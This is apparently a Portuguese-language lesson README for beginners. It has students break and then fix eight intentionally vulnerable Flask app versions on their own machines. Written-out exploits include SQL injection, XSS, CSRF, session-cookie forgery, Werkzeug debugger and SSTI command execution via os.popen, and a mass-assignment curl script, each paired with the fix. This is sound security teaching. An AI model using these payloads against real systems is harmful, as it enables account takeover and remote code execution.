# 🛡️ Segurança web: quebrar e consertar

Aula de **2 horas** para iniciantes. Partimos do **app contador** da
[aula 05 (Flask + Postgres)](../05_flask_postgres/) — um app que fizemos **seguro** de propósito — e
agora o estragamos: cada versão em [`versoes/`](versoes/) tem **uma única falha conhecida**, para
você **ver a vulnerabilidade, explorá-la com as próprias mãos e corrigir**. São as falhas que mais
aparecem em apps reais, organizadas pelo [OWASP Top 10](https://owasp.org/www-project-top-ten/).

> ⚠️ **Estes apps são inseguros DE PROPÓSITO.** Rode **só na sua máquina**, nunca exponha à internet.
> Os ataques aqui são contra o **seu próprio** contêiner local, para aprender a defender. É o mesmo
> espírito de projetos como [DVWA](https://github.com/digininja/DVWA) e
> [OWASP WebGoat](https://owasp.org/www-project-webgoat/). Usar isto contra sistemas de terceiros,
> sem autorização, é crime.

## Como a aula funciona

Cada pasta em [`versoes/`](versoes/) é uma **cópia completa e executável** do app contador, idêntica
à da aula 05 **menos por um defeito proposital**. A "correção" de cada falha é, quase sempre,
voltar ao que o app seguro da aula 05 já fazia — por isso vale abrir os dois lado a lado:

```bash
# o que mudou da versão segura para a vulnerável:
git diff --no-index ../05_flask_postgres/projeto_completo/app.py versoes/01_sql_injection/app.py
```

Para subir **uma** versão (uma de cada vez — todas usam a porta 8000):

```bash
cd versoes/01_sql_injection
cp .env.example .env            # Mac;  no Windows: copy .env.example .env
docker compose up -d --build
# abra http://localhost:8000  (cadastre-se e entre)
```

Para derrubar e **apagar os dados** antes de ir para a próxima versão:

```bash
docker compose down -v
```

> 💡 Cada versão tem o seu próprio banco (volume isolado por pasta). Mesmo assim, derrube com
> `down -v` antes de trocar de versão para não deixar contêineres na porta 8000.

## Preparação (faça antes da aula)

| O que | Para que |
|---|---|
| **Docker Desktop** | subir cada versão (o mesmo da aula 05) |
| **`curl`** | disparar alguns ataques pela linha de comando (já vem no Mac, Git Bash e WSL) |
| **`flask-unsign`** (só a versão 06) | forjar o cookie de sessão: `pip install flask-unsign` |

Ter feito a **[aula 05](../05_flask_postgres/)** antes ajuda muito: aqui mexemos exatamente no mesmo
código. Vale também a **[aula 03 (Docker)](../03_docker/)**.

## Roteiro

| # | Vulnerabilidade | OWASP | Tempo |
|---:|---|---|---:|
| 01 | [SQL Injection no login](versoes/01_sql_injection/) | A03 Injection | 20 min |
| 02 | [XSS armazenado](versoes/02_xss/) | A03 Injection | 20 min |
| 03 | [CSRF](versoes/03_csrf/) | A01 Broken Access Control | 15 min |
| 04 | [Senha em texto puro](versoes/04_senha_texto_puro/) | A02 Cryptographic Failures | 10 min |
| 05 | [IDOR](versoes/05_idor/) | A01 Broken Access Control | 15 min |
| 06 | [SECRET_KEY previsível + debug](versoes/06_secret_debug/) | A05 Security Misconfiguration | 20 min |
| 07 | [SSTI](versoes/07_ssti/) | A03 Injection | 15 min |
| 08 | [Mass assignment](versoes/08_mass_assignment/) | A04/A08 | 15 min |

Cada versão segue o mesmo ritmo: **subir → 🔎 entender a falha → 💥 explorar → 🛡️ corrigir**.

---

## 01 — SQL Injection no login (A03)

📁 [`versoes/01_sql_injection/`](versoes/01_sql_injection/) · 📖 [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)

**🔎 O que é.** A rota `/login` monta a consulta ao banco **colando** o nome digitado dentro do SQL
(`"... WHERE nome = '" + nome + "'"`). O que o usuário escreve deixa de ser *dado* e vira *comando*.

**💥 Como explorar.** Suba a versão, cadastre um usuário (o primeiro vira o "admin" da tabela). Na
tela de login, no campo **Usuário**, digite e mande qualquer senha:

```
' OR '1'='1' --
```

A consulta vira `SELECT id FROM usuarios WHERE nome = '' OR '1'='1' --'`: o `OR '1'='1'` é sempre
verdadeiro, o `--` comenta o resto, a query devolve o **primeiro usuário** e o app te loga como ele —
**sem saber a senha**.

**🛡️ Como corrigir.** Nunca montar SQL com concatenação. Use consulta **parametrizada** / ORM, que
trata o valor como dado — e confira o hash da senha. É o que a aula 05 faz:

```python
usuario = db.session.scalar(select(Usuario).where(Usuario.nome == form.nome.data))
if usuario and usuario.confere_senha(form.senha.data):
    login_user(usuario)
```

---

## 02 — XSS armazenado (A03)

📁 [`versoes/02_xss/`](versoes/02_xss/) · 📖 [OWASP: XSS](https://owasp.org/www-community/attacks/xss/)

**🔎 O que é.** Esta versão ganhou um **nome de exibição** (rota `/perfil`) que aparece no **mural**
(`/mural`) renderizado com `| safe`, que **desliga o escape** do Jinja. HTML que o usuário digitar é
servido como HTML de verdade — inclusive `<script>`.

**💥 Como explorar.** Entre, vá em **Perfil** e salve como nome de exibição:

```html
<img src=x onerror="alert('XSS de ' + document.cookie)">
```

Abra **/mural**: o código roda no navegador de **qualquer pessoa** que vir o mural — dá para roubar
o cookie de sessão de outro usuário, agir no nome dele, redirecionar, etc.

**🛡️ Como corrigir.** Deixe o Jinja escapar (ele faz isso sozinho): **remova o `| safe`**. Só use
`| safe` em HTML que **você** gerou, nunca no que veio do usuário.

```html
<li>{{ u.nome_exibicao }} <small>(@{{ u.nome }})</small></li>
```

---

## 03 — CSRF (A01)

📁 [`versoes/03_csrf/`](versoes/03_csrf/) · 📖 [OWASP: CSRF](https://owasp.org/www-community/attacks/csrf)

**🔎 O que é.** A proteção CSRF foi **desligada** e `/incrementar` passou a aceitar **GET**. Assim,
outro site consegue fazer o **seu** navegador — já logado aqui — disparar ações sem você querer.

**💥 Como explorar.** Logado em `http://localhost:8000`, crie um arquivo `ataque.html` e abra no
**mesmo navegador**:

```html
<h1>Página de um site qualquer</h1>
<!-- só de carregar a "imagem", o contador da vítima sobe -->
<img src="http://localhost:8000/incrementar" width="0" height="0">
```

Volte ao app: o contador subiu **sem você clicar**. Com um `<form>` que se autoenvia dá para fazer o
mesmo com rotas POST.

**🛡️ Como corrigir.** Religar a proteção CSRF e exigir **POST com token** em toda ação que muda
dados — como a aula 05: `CSRFProtect(app)` e `{{ csrf_token() }}`/`form.hidden_tag()` nos formulários.

---

## 04 — Senha em texto puro (A02)

📁 [`versoes/04_senha_texto_puro/`](versoes/04_senha_texto_puro/) · 📖 [OWASP: Password Storage Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html)

**🔎 O que é.** `definir_senha()` guarda a senha **como veio**, sem hash. Qualquer um com acesso ao
banco (um backup vazado, um DBA, um invasor) lê a senha de todo mundo — e as pessoas reusam senhas.

**💥 Como explorar.** Cadastre um usuário e espie o banco:

```bash
docker compose exec db psql -U contador -c "select nome, senha_hash from usuarios"
```

A coluna mostra a **senha em texto puro**. (Na aula 05 aparece um hash `scrypt:...`, ilegível.)

**🛡️ Como corrigir.** Guardar só o **hash** com uma função própria para senhas (bcrypt/scrypt/argon2).
O Werkzeug, que já vem com o Flask, faz isso — como na aula 05:

```python
self.senha_hash = generate_password_hash(senha)   # guarda o hash
check_password_hash(self.senha_hash, senha)        # confere sem nunca "des-hashear"
```

---

## 05 — IDOR: acesso por id na URL (A01)

📁 [`versoes/05_idor/`](versoes/05_idor/) · 📖 [OWASP: IDOR](https://owasp.org/www-community/attacks/Insecure_Direct_Object_Reference)

**🔎 O que é.** A rota `/contador/<id>` devolve o contador do usuário **daquele id**, sem checar se é
o de quem está logado. *IDOR* = **I**nsecure **D**irect **O**bject **R**eference: o id do objeto vai
na URL e o servidor confia nele.

**💥 Como explorar.** Crie dois usuários (um numa janela anônima), cada um com um contador diferente.
Logado como um deles, abra:

```
http://localhost:8000/contador/1
http://localhost:8000/contador/2
http://localhost:8000/contador/3
```

Você vê o contador de **qualquer** usuário só trocando o número — inclusive dos outros.

**🛡️ Como corrigir.** Nunca confiar no id vindo do cliente para decidir o que mostrar. Use o
`current_user`, ou recuse quando `id != current_user.id`:

```python
if id != current_user.id:
    return {"erro": "não autorizado"}, 403
```

---

## 06 — SECRET_KEY previsível + debug ligado (A05)

📁 [`versoes/06_secret_debug/`](versoes/06_secret_debug/) · 📖 [OWASP: Security Misconfiguration](https://owasp.org/Top10/A05_2021-Security_Misconfiguration/)

**🔎 O que é.** Duas configurações erradas de uma vez: a `SECRET_KEY` é **fixa e pública** no código
(`"dev"`) e o servidor roda com **`debug=True`**.

**💥 Como explorar — (a) forjar a sessão.** A `SECRET_KEY` assina o cookie de login; se ela é
conhecida, qualquer um **fabrica** um cookie válido. Com [`flask-unsign`](https://pypi.org/project/flask-unsign/):

```bash
pip install flask-unsign
# vira o usuário de id 1 sem senha nenhuma:
flask-unsign --sign --cookie "{'_user_id': '1'}" --secret 'dev'
```

Cole o valor no cookie `session` do navegador (DevTools → Application → Cookies) e recarregue:
você está logado como o usuário 1.

**💥 Como explorar — (b) console no servidor.** Com `debug=True`, **qualquer erro** abre o
*debugger* interativo do Werkzeug. Abra `http://localhost:8000/boom` (uma divisão por zero): a página
mostra o código e as variáveis. Pegue o **PIN** do debugger nos logs:

```bash
docker compose logs app | grep -i "Debugger PIN"
```

Clique no ícone de console (🖥️) numa linha do traceback, digite o PIN e rode Python **no servidor**:

```python
__import__('os').popen('id').read()
```

**🛡️ Como corrigir.** `SECRET_KEY` **aleatória**, vinda do `.env` (nunca no código); **`debug=False`**
em qualquer lugar que não seja a sua máquina; e servir com **gunicorn**, não com o servidor de
desenvolvimento — tudo como a aula 05.

---

## 07 — SSTI: template com dado do usuário (A03)

📁 [`versoes/07_ssti/`](versoes/07_ssti/) · 📖 [OWASP: SSTI](https://owasp.org/www-community/attacks/Server_Side_Template_Injection)

**🔎 O que é.** A rota `/ola` monta o template **concatenando** o texto da URL com
`render_template_string`. O que o usuário manda vira **parte do template** e o Jinja **avalia** — não
só exibe. *SSTI* = **S**erver-**S**ide **T**emplate **I**njection.

**💥 Como explorar.** Compare:

```bash
curl 'http://localhost:8000/ola?nome=mundo'        # Olá, mundo!
curl -g 'http://localhost:8000/ola?nome={{7*7}}'   # Olá, 49!  ← o servidor calculou
```

> O `-g` desliga o *globbing* do `curl` (senão ele tenta interpretar `{` e `}` e recusa a URL).

Se `{{7*7}}` virou `49`, dá para ir além — vazar segredos e até executar comandos:

```bash
curl -G 'http://localhost:8000/ola' --data-urlencode 'nome={{ config }}'   # vaza a config (SECRET_KEY!)
curl -G 'http://localhost:8000/ola' --data-urlencode "nome={{ cycler.__init__.__globals__.os.popen('id').read() }}"
```

**🛡️ Como corrigir.** Nunca montar o template com dado do usuário. Passe o nome como **variável**
para um template fixo — aí o Jinja **escapa** e **não avalia** o conteúdo:

```python
return render_template("ola.html", nome=nome)   # em ola.html: <h1>Olá, {{ nome }}!</h1>
```

---

## 08 — Mass assignment (A04/A08)

📁 [`versoes/08_mass_assignment/`](versoes/08_mass_assignment/) · 📖 [OWASP: Mass Assignment Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html)

**🔎 O que é.** O cadastro **copia campos do formulário direto para o modelo**. O desenvolvedor
pensou em `nome` e `senha`, mas o código aceita **qualquer** campo que chegue — inclusive `contador`
e `is_admin`, que o usuário não deveria controlar.

**💥 Como explorar.** Mande, no POST do cadastro, campos a mais. Como o formulário tem proteção CSRF,
pegue o token e o cookie primeiro:

```bash
cd versoes/08_mass_assignment
TOKEN=$(curl -s -c cookies.txt http://localhost:8000/cadastro \
        | sed -n 's/.*name="csrf_token"[^>]*value="\([^"]*\)".*/\1/p')
curl -s -b cookies.txt -X POST http://localhost:8000/cadastro \
  --data-urlencode "csrf_token=$TOKEN" \
  --data-urlencode "nome=hacker" \
  --data-urlencode "senha=senhasenha" \
  --data-urlencode "confirmacao=senhasenha" \
  --data-urlencode "is_admin=on" \
  --data-urlencode "contador=99999" -i | head -1
```

Agora entre como `hacker`/`senhasenha` e abra **/admin**: a conta nasceu **administradora** e com o
contador em 99999.

**🛡️ Como corrigir.** Definir **só** os campos que aquela ação pode mudar (uma *allowlist*), nunca
"tudo que veio no formulário":

```python
usuario = Usuario(nome=form.nome.data)   # só o nome
usuario.definir_senha(form.senha.data)   # e a senha; contador/is_admin NÃO vêm do form
```

---

## Problemas comuns

| Sintoma | Causa e solução |
|---|---|
| `port is already allocated` na 8000 | outra versão ainda está de pé. `docker compose down -v` na pasta dela antes de subir outra. |
| `required variable SECRET_KEY is missing` | falta `.env`. Rode `cp .env.example .env` (a versão 06 não precisa). |
| O exploit da 02 não roda o `<script>` | navegadores bloqueiam `<script>` injetado via innerHTML; por isso usamos `<img onerror=...>`. |
| `flask-unsign: command not found` (06) | `pip install flask-unsign` no seu ambiente (fora do contêiner). |
| A página de erro bonita não aparece (06) | confira que a 06 usa `python app.py` (debug), não o gunicorn — veja o `Dockerfile` dela. |
| Mudei o `app.py` e nada mudou | reconstrua a imagem: `docker compose up -d --build`. |

## Limpeza

```bash
docker compose down -v        # na pasta da versão que estiver de pé
```
